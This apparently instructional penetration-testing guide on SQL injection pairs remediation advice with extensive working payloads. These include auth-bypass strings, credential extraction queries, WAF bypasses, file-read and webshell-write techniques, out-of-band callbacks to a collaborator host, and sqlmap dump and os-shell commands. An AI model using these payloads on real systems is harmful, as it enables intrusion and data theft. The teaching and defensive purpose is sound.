# 01 — SQL Injection

> **Level:** Zero → Research · **Impact:** Auth bypass → data breach → file access → RCE → cloud pivot · **CWE-89** · **OWASP A03:2021**

---

## TL;DR

SQL injection happens when user-controlled data changes the **structure** of a SQL query instead of being treated as a **value**. It survives in 2026 because of string-concatenated queries, unsafe ORM fragments, dynamic identifiers (`ORDER BY`, table/column names), and second-order flows. The exploitation ladder is: **break the syntax → confirm an oracle → extract data or bypass auth → abuse DB features (file read/write, network, RCE) → pivot**. Defenses that actually work are parameterized queries and allowlisted identifiers; WAFs and escaping are patches, not fixes.

---

## 1. First principles

### 1.1 The broken trust boundary

A SQL engine parses a string into a token stream, then into a syntax tree. If the application builds that string by concatenation:

```php
$q = "SELECT * FROM users WHERE email = '" . $_POST['email'] . "' AND active = 1";
```

then input `' OR 1=1-- -` becomes:

```sql
SELECT * FROM users WHERE email = '' OR 1=1-- -' AND active = 1
```

The data (`' OR 1=1-- -`) is now **syntax**: a string terminator, a boolean operator, and a comment. The engine cannot tell attacker input from developer intent because the boundary between the two was erased before parsing.

If instead the query is sent with a bound parameter:

```php
$q = "SELECT * FROM users WHERE email = ? AND active = 1";
$stmt = $pdo->prepare($q);
$stmt->execute([$_POST['email']]);
```

the database receives the parse tree first and the data second. The value `' OR 1=1-- -` is compared as a literal email address and matches nothing. **The grammar is fixed; the data can never become code.**

### 1.2 Why it still exists

- String concatenation in legacy code and quick scripts.
- ORM **raw fragments**: `whereRaw("name = '$name'")`, `createQuery("... " + input)`, `$query->filterXPath(...)`.
- Dynamic **identifiers**: sorting (`ORDER BY $col`), table/column selection, report builders, filter builders. You cannot bind an identifier with a normal placeholder in most drivers.
- **Second-order** flows: storing a value safely, then using it unsafely later in an admin report, export, or background job.
- **JSON/array filters** passed to `WHERE IN (...)` or JSON path functions.
- **Stored procedures** that build dynamic SQL internally.
- Escaping used incorrectly: wrong charset, applied before another decode, `addslashes` with multi-byte charsets (historical), manual `str_replace("'", "''")` bypassed by numeric context or second-order.
- **NoSQL and ORM query languages** have analogues (see [02-nosql-ldap-xpath.md](02-nosql-ldap-xpath.md)).

### 1.3 Variants map

| Variant | How the data comes back | When to use |
|---|---|---|
| **In-band error-based** | DB error text in the response | Error messages visible; fastest extraction |
| **In-band UNION** | Extra rows merged into the result | Query result is rendered; column count matchable |
| **Blind boolean** | True/false changes the page | No output, no errors; still need many requests |
| **Blind time-based** | `SLEEP`/`WAITFOR` delay under a condition | No output at all; slower but robust |
| **Out-of-band (OOB)** | DNS/HTTP callback to you | Egress allowed from the DB host; useful when blind is unreliable |
| **Stacked queries** | Second statement executed | Driver allows `;` (MSSQL, PostgreSQL, some MySQL configs) |
| **Second-order** | Payload stored, interpreted later | Registration/profile/import → admin report |
| **ORM / JPQL / HQL injection** | ORM query built from input | Java/JS/PHP ORM raw fragments |
| **SQLite-specific** | `sqlite_master`, `ATTACH DATABASE` | Embedded/mobile/local apps |

---

## 2. Where it lives

| Surface | Typical query | Notes |
|---|---|---|
| Login / registration | `WHERE user='$u' AND pass='$p'` | Auth bypass, credential extraction |
| Search / filters | `WHERE title LIKE '%$q%'` | UNION/boolean; often reflected |
| Sorting / pagination | `ORDER BY $sort $dir`, `LIMIT $off,$n` | Identifier injection; no quotes |
| Product/category pages | `WHERE id = $id` | Numeric context; simplest |
| APIs (JSON/REST) | `SELECT ... WHERE id = ${id}` | Hidden params, version drift |
| GraphQL resolvers | raw SQL in resolvers | Test arguments and nested fields |
| Reports / exports | Dynamic columns/aggregations | Second-order, high impact |
| Admin panels | User list search, audit logs | Post-auth, high privilege |
| File/import features | CSV/XML import into INSERTs | Batched, error-prone |
| Headers/cookies | `User-Agent`, `X-Forwarded-For`, custom headers into logs/queries | Log analysis pages, geo/IP lookup |
| Stored procedures | Dynamic SQL inside `EXEC` | Harder to see, often privileged |
| Webhooks/integrations | Lookups by external ID | Untrusted partner data |

---

## 3. Detection ladder

### Level 0 — Recognize the signs

- Error pages: `You have an error in your SQL syntax`, `ORA-01756`, `unclosed quotation mark`, `SQLSTATE[42000]`, `syntax error at or near`.
- Behavior changes when input contains quotes or arithmetic (`2-1` returns the item for `1`).
- Parameters that look like identifiers: `id=`, `sort=`, `order=`, `filter=`, `where=`, `include=`, `fields=`, `group=`, `limit=`.
- Response time changes with `SLEEP`-like inputs.
- Stack traces with SQL in debug responses (also see [21-information-disclosure-secrets-misconfig.md](21-information-disclosure-secrets-misconfig.md)).

### Level 1 — The quote and arithmetic probe

Establish a **baseline**, then send a **negative control** of the same shape:

```http
GET /product?id=1 HTTP/1.1
→ 200, "Product 1"

GET /product?id=1' HTTP/1.1
→ 500, SQL syntax error            ← candidate string context

GET /product?id=2-1 HTTP/1.1
→ returns Product 1                ← candidate numeric context
```

Test each delimiter independently: `'`, `"`, `` ` ``, `\`, `)`, `;`. On JSON-body endpoints, test `{"id":"1'"}` and `{"id":1}` separately.

> **Negative control rule:** A 500 on `'` alone is a hint. Before calling it SQLi, show that `'` changes behavior while a random string of the same length does not, and that closing the quote restores the response.

### Level 2 — Confirm a boolean oracle

For a string context:

```text
1' AND '1'='1'-- -     → same as baseline
1' AND '1'='2'-- -     → different (empty, error, or different content)
```

For a numeric context:

```text
1 AND 1=1
1 AND 1=2
```

Notes:

- Comment syntax is DBMS-specific: `-- ` (MySQL needs space or newline), `#` (MySQL), `/* */` (all).
- URL-encode: `--%20-` or `--+-` (`+` = space in form data).
- If quotes are filtered, try numeric context or alternate quote characters; if `AND` is filtered, try `&&` (MySQL), `OR` → `||`.

### Level 3 — Fingerprint the DBMS

| DBMS | Probe | Expected |
|---|---|---|
| MySQL / MariaDB | `' AND @@version LIKE '5%'-- -` or `UNION SELECT @@version` | version string |
| PostgreSQL | `' AND version() LIKE 'PostgreSQL%'-- -` | `PostgreSQL 16...` |
| MSSQL | `' AND @@version LIKE '%Microsoft%'-- -` | `Microsoft SQL Server` |
| Oracle | `' AND (SELECT banner FROM v$version WHERE ROWNUM=1) LIKE '%Oracle%'-- -` | Oracle banner |
| SQLite | `' AND sqlite_version() LIKE '3%'-- -` | version |

Or force distinctive errors: `' AND 1=CONVERT(int,@@version)-- -` (MSSQL), `' AND EXTRACTVALUE(1,CONCAT(0x7e,@@version))-- -` (MySQL, older), `' AND CAST(version() AS int)=1-- -` (PostgreSQL).

### Level 4 — Characterize filters and edge cases

- Which keywords are blocked: `UNION`, `SELECT`, `AND`, `OR`, `SLEEP`, `information_schema`?
- Which characters are blocked: quotes, spaces, `,`, `=`, `(`, `)`, `#`, `--`, `/*`?
- Is it a WAF (403 page, vendor header) or app logic (custom error, silent removal)?
- Is the parameter reflected in multiple contexts (HTML + SQL)? 
- Is there **second-order** behavior (stored value later used)?
- Resilience: do time-based probes produce consistent delays (median of 5)?

---

## 4. Exploitation ladder

### 4.1 Minimal proof (safe, read-only)

Goal: prove control of query logic without touching data.

```http
# String context
GET /product?id=1' AND '1'='1'-- -     → normal page (≈ baseline)
GET /product?id=1' AND '1'='2'-- -     → empty/different page

# Numeric context
GET /product?id=1 AND 1=1              → normal
GET /product?id=1 AND 1=2              → different

# Boolean extraction of a fixed value (no DB data needed)
GET /product?id=1 AND (1=1)            → true
GET /product?id=1 AND (1=0)            → false
```

Report this as "SQL injection — boolean-based, confirmed with paired true/false requests and baseline comparison". Do not dump data to prove it.

### 4.2 Authentication bypass

Query shape: `SELECT * FROM users WHERE username='$u' AND password='$p'`.

```text
username: admin'--
username: admin' #
username: ' OR '1'='1'--
username: ' OR 1=1-- -
username: ' OR 1=1 LIMIT 1-- -
username: " OR ""="
username: ') OR ('1'='1'--
username: admin'/*                 (comment out password check)
password: anything
```

If the query uses a hash comparison (`password = MD5('$p')`), you usually cannot bypass with a quote unless the password check is separate. Union/creation of a user may work if stacked queries are allowed. Always confirm which account you landed in; prefer a test account you own.

### 4.3 UNION-based extraction

**Step 1 — find the column count.**

```sql
' ORDER BY 1-- -
' ORDER BY 2-- -
...
' ORDER BY 10-- -      → error at N+1 → N columns
```

Alternative: `' UNION SELECT NULL-- -`, `' UNION SELECT NULL,NULL-- -`, increasing until no error.

**Step 2 — find displayed columns.**

```sql
' UNION SELECT 1,2,3,4-- -
```

The page shows which numbers appear. Put strings on those positions.

**Step 3 — fingerprint and extract in the same union.**

```sql
' UNION SELECT 1,@@version,3,4-- -                    -- MySQL/MSSQL
' UNION SELECT 1,version(),3,4-- -                     -- PostgreSQL
' UNION SELECT 1,(SELECT banner FROM v$version WHERE ROWNUM=1),3,4-- -   -- Oracle
' UNION SELECT 1,sqlite_version(),3,4-- -             -- SQLite
```

**Step 4 — schema.**

```sql
-- MySQL / PostgreSQL / MSSQL
' UNION SELECT 1,GROUP_CONCAT(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -
-- PostgreSQL: string_agg(table_name, ',')
-- MSSQL: STRING_AGG(table_name, ',') (2017+) or FOR XML PATH
-- Oracle
' UNION SELECT 1,LISTAGG(table_name, ',') WITHIN GROUP (ORDER BY table_name),3 FROM all_tables-- -
-- SQLite
' UNION SELECT 1,GROUP_CONCAT(name),3 FROM sqlite_master WHERE type='table'-- -
```

**Step 5 — columns and minimal rows.**

```sql
' UNION SELECT 1,GROUP_CONCAT(column_name),3 FROM information_schema.columns WHERE table_name=0x7573657273-- -
' UNION SELECT 1,GROUP_CONCAT(username,0x3a,password),3 FROM users-- -
```

MySQL hex literals avoid quote filters: `0x7573657273` = `users`. On PostgreSQL use `CHR()`/`$$users$$`; MSSQL `CHAR()`/`CONCAT`; Oracle `CHR()`.

### 4.4 Error-based extraction (when UNION is blocked)

MySQL (older versions / functions still available depending on config):

```sql
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()),0x7e))-- -
' AND UPDATEXML(1,CONCAT(0x7e,(SELECT version()),0x7e),1)-- -
' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
```

MSSQL:

```sql
' AND 1=CONVERT(int,(SELECT @@version))-- -
' AND 1=CONVERT(int,(SELECT table_name FROM information_schema.tables FOR JSON PATH))-- -
```

PostgreSQL (error text via type cast):

```sql
' AND 1=CAST((SELECT current_database()) AS int)-- -
```

Oracle (UTL_INADDR error contains hostname → embeds subquery result):

```sql
' AND 1=UTL_INADDR.GET_HOST_ADDRESS((SELECT banner FROM v$version WHERE ROWNUM=1))-- -
```

Error-based is often cleaner than blind because one request returns a whole value. It breaks if errors are suppressed, so test both.

### 4.5 Blind boolean extraction

```sql
-- Database name length and characters
' AND LENGTH(database())=5-- -
' AND SUBSTRING(database(),1,1)='a'-- -
' AND ASCII(SUBSTRING(database(),1,1))>97-- -
' AND (SELECT COUNT(*) FROM users)>0-- -
-- PostgreSQL: SUBSTRING / LENGTH work; MSSQL: LEN / SUBSTRING; Oracle: LENGTH / SUBSTR, FROM dual
```

Binary search with `ASCII(...)>N` cuts requests from ~95 per character to ~7. Automate only after manual confirmation of the oracle.

### 4.6 Blind time-based

```sql
-- MySQL
' AND IF(SUBSTRING(database(),1,1)='a',SLEEP(3),0)-- -
' AND SLEEP(0)-- -                         -- baseline
-- PostgreSQL
' AND 1=(SELECT 1 FROM pg_sleep(3))-- -
'; SELECT pg_sleep(3)-- -                  -- if stacked allowed
-- MSSQL
'; WAITFOR DELAY '0:0:3'-- -
' IF(1=1) WAITFOR DELAY '0:0:3'-- -
-- Oracle
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)-- -
-- SQLite
' AND 1=randomblob(100000000)-- -          -- heavy query; lab only, can be DoS
```

Discipline:

- Baseline latency first; run each probe 3–5 times; take the median.
- Use a condition that is false in the baseline (`IF(condition, SLEEP(3), 0)`).
- Avoid `SLEEP(60)` or `BENCHMARK` with huge counts on production; you are proving a bug, not DoSing.

### 4.7 File read, file write, and RCE

These steps increase impact. Only proceed if the engagement requires proving impact and you are authorized for that impact class.

| DBMS | File read | File write | Command execution |
|---|---|---|---|
| **MySQL** | `LOAD_FILE('/etc/passwd')` (needs `FILE`, `secure_file_priv` allows path) | `SELECT '...' INTO OUTFILE '/var/www/html/x.php'` (`FILE`, `secure_file_priv`, `FILE` priv, `--secure-file-priv=""`) | UDF (`lib_mysqludf_sys`), plugin dir writable; rarely |
| **PostgreSQL** | `pg_read_file('/etc/passwd')` (superuser or `pg_read_server_files`) | `COPY (SELECT '...') TO '/var/www/html/x.php'` (superuser) | `COPY ... FROM PROGRAM 'id'` (superuser); `CREATE EXTENSION` with untrusted languages |
| **MSSQL** | `OPENROWSET(BULK 'C:\Windows\win.ini', SINGLE_CLOB)` | `xp_cmdshell` redirect, `sp_OACreate` + `ADODB.Stream` | `xp_cmdshell` (if enabled), `sp_OACreate` COM, CLR, Agent jobs |
| **Oracle** | `UTL_FILE.FOPEN` with a directory object | `UTL_FILE` write to webroot if accessible | Java stored procedures, `DBMS_SCHEDULER` |
| **SQLite** | `readfile()` only if CLI/extension present | `ATTACH DATABASE '/var/www/x.php' AS x; CREATE TABLE x (c TEXT); INSERT ...` | `load_extension()` if enabled |

Details and chains: [chains/03-sqli-to-rce.md](../chains/03-sqli-to-rce.md).

### 4.8 Privilege and environment enumeration

```sql
-- MySQL
SELECT user(), current_user(), @@version, @@version_comment;
SELECT grantee, privilege_type FROM information_schema.user_privileges;
SHOW VARIABLES LIKE 'secure_file_priv';
-- PostgreSQL
SELECT current_user, session_user, version();
SELECT rolname, rolsuper, rolcreaterole, rolcreatedb FROM pg_roles WHERE rolname=current_user;
-- MSSQL
SELECT SUSER_SNAME(), IS_SRVROLEMEMBER('sysadmin'), @@version;
SELECT name, is_disabled FROM sys.sql_logins;
-- Oracle
SELECT USER FROM dual;
SELECT * FROM session_privs;
```

Also map: linked servers (MSSQL `sys.servers`), cloud identity hints (instance metadata via DB features), shared drives, and backup paths. These feed later chains (cloud, AD, internal pivoting).

---

## 5. DBMS quick reference

| Feature | MySQL/MariaDB | PostgreSQL | MSSQL | Oracle | SQLite |
|---|---|---|---|---|---|
| Comment | `-- `, `#`, `/* */` | `--`, `/* */` | `--`, `/* */` | `--`, `/* */` | `--`, `/* */` |
| Concatenation | `CONCAT(a,b)` or `a b` | `a \|\| b`, `CONCAT` | `a + b`, `CONCAT` | `a \|\| b`, `CONCAT` | `a \|\| b` |
| Version | `@@version`, `VERSION()` | `version()` | `@@version` | `v$version` | `sqlite_version()` |
| Current DB | `database()` | `current_database()` | `DB_NAME()` | `SYS_CONTEXT('USERENV','DB_NAME')` | `sqlite_master` |
| Current user | `user()`, `current_user()` | `current_user` | `SUSER_SNAME()` | `USER` | — |
| Limit | `LIMIT n,m` | `LIMIT n OFFSET m` | `TOP n`, `OFFSET ... FETCH` | `ROWNUM`, `FETCH FIRST n ROWS ONLY` | `LIMIT n OFFSET m` |
| Delay | `SLEEP(n)` | `pg_sleep(n)` | `WAITFOR DELAY` | `DBMS_PIPE.RECEIVE_MESSAGE` | heavy query |
| String join from rows | `GROUP_CONCAT(x)` | `string_agg(x, ',')` | `STRING_AGG` / `FOR XML PATH` | `LISTAGG` | `GROUP_CONCAT` |
| Substring | `SUBSTRING`/`MID` | `SUBSTRING`/`SUBSTR` | `SUBSTRING` | `SUBSTR` | `SUBSTR` |
| ASCII | `ASCII`, `ORD` | `ASCII` | `ASCII` | `ASCII` | `unicode()` |
| Schema catalog | `information_schema` | `information_schema`, `pg_catalog` | `information_schema`, `sys.*` | `all_tables`, `all_tab_columns` | `sqlite_master` |
| Stacked queries | Usually no (driver-dependent) | Yes | Yes | Usually no in SQL*Plus-style | Yes in `executescript` |

### 5.1 Identifier injection

Strings are not the only context. Sorting and report builders often do:

```sql
SELECT * FROM orders ORDER BY $column $direction
```

Quotes cannot be used in an identifier context. Payloads:

```sql
-- MSSQL / MySQL / PostgreSQL: CASE expression sorts by a boolean condition
ORDER BY (CASE WHEN (SELECT SUBSTRING(database(),1,1))='a' THEN id ELSE name END)
-- MySQL: boolean blind via ordering
ORDER BY IF(condition, id, name)
-- ORDER BY with subquery (PostgreSQL allows scalar subqueries)
ORDER BY (SELECT 1)
```

If a column allowlist exists, try case, trailing spaces, encoding, or table-qualified names; if none works, this vector may be closed — move to another parameter.

---

## 6. Contexts and payload construction

### 6.1 String vs numeric

```sql
-- String (single quote)
' OR '1'='1'-- -
') OR ('1'='1'-- -
-- String (double quote, e.g. mysqli/PDO with double-quoted SQL)
" OR "1"="1"-- -
-- Numeric
1 OR 1=1
1; WAITFOR DELAY '0:0:3'-- -      (MSSQL)
```

### 6.2 `LIKE` context

```sql
%' OR 1=1-- -
%' AND (SELECT SUBSTRING(database(),1,1))='a'-- -
```

Watch how `%` is placed by the app; sometimes the input is wrapped as `'%$q%'`, so the closing quote comes after the trailing `%`.

### 6.3 `IN` and `LIMIT`

```sql
-- WHERE id IN (1,2,3)
1) OR 1=1-- -
-- LIMIT 0,10 (MySQL) / LIMIT 10 OFFSET 0
1 UNION SELECT ...
```

### 6.4 JSON columns

```sql
-- MySQL JSON path string context
' OR JSON_EXTRACT((SELECT ...))-- -
```

### 6.5 Second-order

Store a benign-looking value at registration:

```text
username: admin'--
```

Later, an admin report runs `UPDATE users SET last_login=NOW() WHERE username='admin'--'`. The payload was never evaluated at input time. Test by registering/updating a record, then triggering the downstream action (profile view, report, export, password reset). See [chains/03-sqli-to-rce.md](../chains/03-sqli-to-rce.md) for a full second-order walk-through.

### 6.6 ORM fragments (JPQL/HQL, ActiveRecord, Eloquent, Prisma raw)

Unsafe:

```java
em.createQuery("SELECT u FROM User u WHERE u.name = '" + name + "'");
```

```php
User::whereRaw("email = '$email'")->first();
```

```js
prisma.$queryRawUnsafe(`SELECT * FROM users WHERE email = '${email}'`);
```

Test with `' OR '1'='1` (JPQL/HQL) and note that ORM syntax may not allow comments the same way. Safe alternatives: named/positional parameters, `where`, `whereRaw` with bindings, `Prisma.sql` tagged templates.

---

## 7. Bypass matrix

| Defense / filter | What it blocks | Bypass principles | Example |
|---|---|---|---|
| Keyword denylist (`UNION`, `SELECT`) | Literal keywords | Case, comments inside keyword, alternate syntax, encoding | `/*!50000UNION*/ /*!50000SELECT*/`, `uNiOn SeLeCt`, `%55NION` |
| Space filter | Spaces | SQL comments, tabs/newlines, parentheses | `UNION/**/SELECT`, `UNION%09SELECT`, `UNION(SELECT...)` |
| Quote filter | `'` `"` | Numeric context, hex literals, `CHAR()`, DB-specific quoting | `0x61646d696e`, `CHAR(97,100,109,105,110)`, `CONCAT(CHAR(...))` |
| `AND`/`OR` filter | Boolean keywords | `&&`, `\|\|`, `XOR`, arithmetic, `BETWEEN` | `1 && 1=1`, `1 \|\| 1=2` |
| `=` filter | Equals sign | `LIKE`, `REGEXP`, `IS`, `BETWEEN`, `<>`, `!=` | `SUBSTRING(database(),1,1) LIKE 'a'` |
| `,` filter | Commas | `LIMIT n OFFSET m`, `SUBSTRING(x FROM 1 FOR 1)`, `JOIN`, `CASE` | `SUBSTRING(database() FROM 1 FOR 1)='a'` |
| Comment filter | `--`, `#`, `/*` | Line terminator, `;%00`, balance without comments | `' OR 1=1 OR 'a'='a` |
| Function denylist (`SLEEP`, `BENCHMARK`) | Time functions | Alternate delay/heavy query, conditional expression | `AND (SELECT COUNT(*) FROM generate_series(1,10000000))>0` (PostgreSQL) |
| `information_schema` blocked | Schema catalog | `mysql.user`, `pg_catalog`, `sys.*`, `all_tables`, error/boolean extraction | `SELECT group_concat(table_name) FROM mysql.innodb_table_stats` |
| Parentheses filter | Function calls | `ORDER BY`, `CASE` without parentheses, subqueries via `IN` | `ORDER BY IF(...)` may still need parens; use `CASE` |
| Length limit | Long payloads | Shorten with hex, aliases, HTTP parameter pollution, header split | `'OR 1=1#` |
| WAF (Cloudflare, ModSecurity, AWS WAF) | Patterns + normalization | Parser differentials, encoding, alternate syntax, body format, HTTP/2 | See [bypass/00-waf-filter-bypass.md](../bypass/00-waf-filter-bypass.md) |

### 7.1 MySQL versioned comments

MySQL executes the content of `/*!...*/` as code:

```sql
/*!50000SELECT*/ 1
/*!50000UNION*/ /*!50000SELECT*/ 1,2,3
```

Some WAFs strip ordinary comments but miss versioned comments (and vice versa). Test both.

### 7.2 Scientific notation and arithmetic in numeric contexts

```sql
1e0 UNION SELECT ...          -- MySQL accepts 1e0 as numeric
0x31 = 1                      -- hex literal
1+1 = 2
```

### 7.3 HTTP-layer tricks

- **Parameter pollution**: `?id=1&id=1'` — framework vs WAF may pick different occurrences.
- **JSON body vs form body**: WAF parses form only; backend parses JSON.
- **Content-Type confusion**: `application/x-www-form-urlencoded` with JSON body or vice versa.
- **Chunked encoding / HTTP/2**: WAF doesn't normalize; see smuggling.
- **Double URL encoding**: if the app decodes twice.
- **Case-insensitive keyword checks**: `SeLeCt`.

---

## 8. Blind and out-of-band

### 8.1 Boolean automation logic

For each character position `i` and candidate `c`:

```
cond = (ASCII(SUBSTRING((SELECT database()),i,1)) > mid)
payload = f"1 AND ({cond})-- -"
response -> oracle(true/false)
```

Compare to a baseline and a known-false control. Use a ratio (e.g., response length difference > 20%) rather than exact equality.

### 8.2 Time-based discipline

- Baseline: 5 requests with `SLEEP(0)` or no payload.
- True probe: 5 requests with `IF(<condition>, SLEEP(3), 0)`.
- False probe: 5 requests with `IF(NOT <condition>, SLEEP(3), 0)`.
- Criterion: median(t_true) − median(t_false) > 2.5s.
- Avoid concurrency when measuring time.

### 8.3 OOB by DBMS

| DBMS | DNS / SMB | HTTP |
|---|---|---|
| MSSQL | `EXEC master..xp_dirtree '\\<rand>.$COLLAB\a'` | `xp_cmdshell 'curl http://...'` (if enabled) |
| MySQL (Windows) | `LOAD_FILE('\\\\<rand>.$COLLAB\\a')`; `INTO OUTFILE` to UNC | UDF `sys_eval` if installed |
| Oracle | — | `UTL_HTTP.REQUEST('http://<rand>.$COLLAB/')` (ACL may block) |
| PostgreSQL | — | `COPY (SELECT '') TO PROGRAM 'nslookup <rand>.$COLLAB'` (superuser) |
| SQLite | — | None built-in |

Oracle bypasses for network restrictions: `UTL_INADDR.GET_HOST_ADDRESS`, `DBMS_LDAP`, `HTTPURITYPE`. Always verify the callback timestamp and unique label.

### 8.4 Bypassing quote filters with `CHR`/`CHAR`

```sql
-- MySQL
' AND SUBSTRING(database(),1,1)=CHAR(97)-- -
' AND SUBSTRING(database(),1,1)=0x61-- -
-- MSSQL
' AND SUBSTRING(DB_NAME(),1,1)=CHAR(97)-- -
-- Oracle
' AND SUBSTR(USER,1,1)=CHR(83)-- -
```

---

## 9. Tooling

### 9.1 Manual first

```bash
# Baseline and quote probe
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "https://$TARGET/product?id=1"
curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "https://$TARGET/product?id=1'"

# Boolean pair (URL-encoded)
curl -sk "https://$TARGET/product?id=1%27%20AND%20%271%27%3D%271%27--%20-"
curl -sk "https://$TARGET/product?id=1%27%20AND%20%271%27%3D%272%27--%20-"
```

### 9.2 sqlmap (authorized targets only)

```bash
# Safe baseline scan
sqlmap -u "https://$TARGET/product?id=1" --batch --level=2 --risk=1

# Capture a request from Burp and test a specific parameter
sqlmap -r request.txt -p id --batch --level=3 --risk=1

# Force techniques (B=boolean, E=error, U=union, S=stacked, T=time, Q=inline)
sqlmap -r request.txt -p id --technique=B --batch

# Enumerate (minimal proof: one database, one table, limited rows)
sqlmap -r request.txt -p id --dbs --batch
sqlmap -r request.txt -p id -D appdb --tables --batch
sqlmap -r request.txt -p id -D appdb -T users --columns --batch
sqlmap -r request.txt -p id -D appdb -T users -C username,password --start=1 --stop=5 --dump --batch

# Tamper scripts
sqlmap -r request.txt -p id --tamper=space2comment,between,randomcase --batch

# File read (only if authorized and needed for impact proof)
sqlmap -r request.txt -p id --file-read=/etc/passwd --batch
```

**Safety notes**

- `--risk=3` enables destructive/heavy payloads (e.g., heavy time queries, `OR`-based updates). Do not use on production.
- `--os-shell`/`--os-pwn` write files and execute commands. Use only in labs or with explicit permission and cleanup.
- `--dump-all` on a production DB is data exfiltration with legal consequences beyond the bug. Dump the minimum to prove access, then stop.
- Rate-limit: `--delay=1`, `--threads=1` for sensitive targets.

### 9.3 Other helpers

- **Burp Intruder / Turbo Intruder** — blind boolean automation.
- **Ghauri / jSQL** — alternatives with different tamper behavior.
- **Custom Python** — when you need exact control of timing, encoding, or session state.
- **ffuf** — parameter discovery (`-w burp-parameter-names.txt`) to find hidden injectable params.
- **NoSQLMap** — for MongoDB/NoSQL variants; see [02-nosql-ldap-xpath.md](02-nosql-ldap-xpath.md).

---

## 10. Chains and real-world impact

| Primitive | Chain | Result |
|---|---|---|
| Login bypass | → admin session → upload/plugin/template edit | Admin takeover / RCE |
| UNION dump | → password hashes → cracking/reuse | Account takeover, lateral movement |
| DB config read | → DB creds, API keys, cloud tokens | Cloud/internal pivot |
| File write | → webshell in webroot | RCE (see [chains/03-sqli-to-rce.md](../chains/03-sqli-to-rce.md)) |
| MSSQL `xp_cmdshell` | → OS command → reverse shell | Server compromise |
| Second-order | → stored payload triggers in admin report | Privileged SQL context |
| SQLi + XSS | → extract tokens → stored XSS in admin panel | Admin compromise (see [chains/02-xss-to-account-takeover.md](../chains/02-xss-to-account-takeover.md)) |
| SSRF via DB (MSSQL `xp_dirtree`) | → internal services | Network pivot (see [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md)) |

### Real-world patterns

1. **The login form is not the target.** High-impact SQLi often lives in filters/reports/admin exports (boolean blind) or JSON APIs. Scan authenticated surfaces, not just public pages.
2. **ORM does not save you.** `whereRaw`, `Db::raw`, `createQuery`, and dynamic sorting are the usual culprits.
3. **Second-order is the difference between medium and critical.** A quote stored in a username that later lands in `WHERE username='...'` in an admin panel gives privileged execution where WAF/input filtering may be absent.
4. **MySQL `secure_file_priv` blocks file write.** Do not assume RCE; read the variable and test `LOAD_FILE` first.
5. **MSSQL `xp_cmdshell` is often disabled** but `sp_OACreate`, CLR, and `xp_dirtree` (for NTLM capture) often are not. A single `xp_dirtree` callback can produce an NTLM hash for relay — that is a chain, not a standalone bug.
6. **PostgreSQL superuser is powerful**: `COPY FROM PROGRAM`, `pg_read_file`, `lo_import`, `CREATE EXTENSION`. Non-superuser roles with `pg_execute_server_program` / `pg_read_server_files` are equally interesting.
7. **Cloud identity from DB**: managed databases have IAM roles attached; MSSQL `xp_cmdshell`/Postgres `COPY FROM PROGRAM` can hit `169.254.169.254` or cloud metadata endpoints; MySQL UDF can too. This chains into cloud takeover.

---

## 11. Remediation

### Primary (root-cause)

1. **Parameterized queries** for all values:
   - PHP: PDO/MySQLi prepared statements with `ATTR_EMULATE_PREPARES=false`.
   - Java: `PreparedStatement`, JPA named parameters.
   - .NET: `SqlParameter`/Dapper parameters.
   - Node: `?` placeholders for `mysql2`/`pg`, `Prisma.sql` tagged templates.
   - Python: DB-API parameter tuples (`cursor.execute("... %s", (val,))`).
2. **Allowlist identifiers** (column names, sort order, table names) against a fixed map; never concatenate them.
   - `ORDER BY` → map `?sort=date` to `"created_at"`.
   - Report columns → map keys to known columns.
3. **Stored procedures** with parameterized inputs; never `EXEC('...' + @input)`.
4. **ORM discipline**: ban raw fragments or require bindings; code review for `raw`, `literal`, `unsafe`, string templates.

### Defense in depth

- **Least privilege DB accounts**: no `FILE`, no `xp_cmdshell`, no `pg_read_file`, no DDL for app users; separate reporting/read-only accounts.
- **Disable dangerous features**: `xp_cmdshell`, `OLE Automation`, `secure_file_priv` set to a safe directory (MySQL), revoke `EXECUTE` on `pg_read_file`/`COPY` from non-superusers, restrict `UTL_FILE` directories.
- **WAF / RASP** as detection and speed bump; rate limit and alert on SQL error spikes.
- **Error handling**: generic error pages, log details server-side only.
- **Monitoring**: DB error logs, anomalous query patterns, `information_schema` access from app accounts.
- **Tests**: SAST (semgrep/CodeQL), DAST (sqlmap/ZAP) in CI against staging, dependency scanning for ORM CVEs.
- **Secrets**: do not store plaintext API keys/cloud credentials in databases readable by app users; rotate if exposed.

---

## 12. Checklist

- [ ] Baseline and negative control recorded for each parameter
- [ ] Tested quote (`'`, `"`, `` ` ``) and numeric/arithmetic contexts
- [ ] Tested `AND/OR` boolean pairs; comments and DBMS identified
- [ ] Tested `ORDER BY`, `LIMIT`, `LIKE`, `IN`, and JSON contexts
- [ ] Tested second-order: register/update payload then trigger admin/report/export
- [ ] Tested pre- and post-auth surfaces, APIs, JSON bodies, headers/cookies
- [ ] Tested filter/WAF behavior; bypass reasons understood (not just payload list)
- [ ] Confirmed via an independent oracle (boolean + time or error)
- [ ] Escalated only to the needed impact; minimal data extracted; redacted
- [ ] Checked DB privileges and dangerous features if impact requires
- [ ] Raw request/response evidence saved; timestamps and repeat counts recorded
- [ ] Test artifacts/users/databases removed
- [ ] Finding includes root cause, impact, evidence, chain, and remediation

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — SQL injection labs (error, UNION, blind boolean, blind time, OOB, second-order, WAF bypass).
- **DVWA**, **OWASP Juice Shop**, **bWAPP**, **SQLi Labs** (various authors), **WebGoat**.
- **HackTheBox** web challenges and retired machines; **TryHackMe** SQLi rooms.
- **sqlmap** documentation: usage, techniques, tamper scripts, `--eval`.
- **OWASP**: SQL Injection Prevention Cheat Sheet, Query Parameterization Cheat Sheet, WSTG-INPV-05.
- **PortSwigger Research**: SQL injection without commas/spaces; WAF bypass papers.
- Vendor docs: MySQL `secure_file_priv`/`INTO OUTFILE`, PostgreSQL `COPY`/`pg_read_file`, SQL Server `xp_cmdshell`/`OPENROWSET`, Oracle `UTL_HTTP`/`UTL_FILE`.

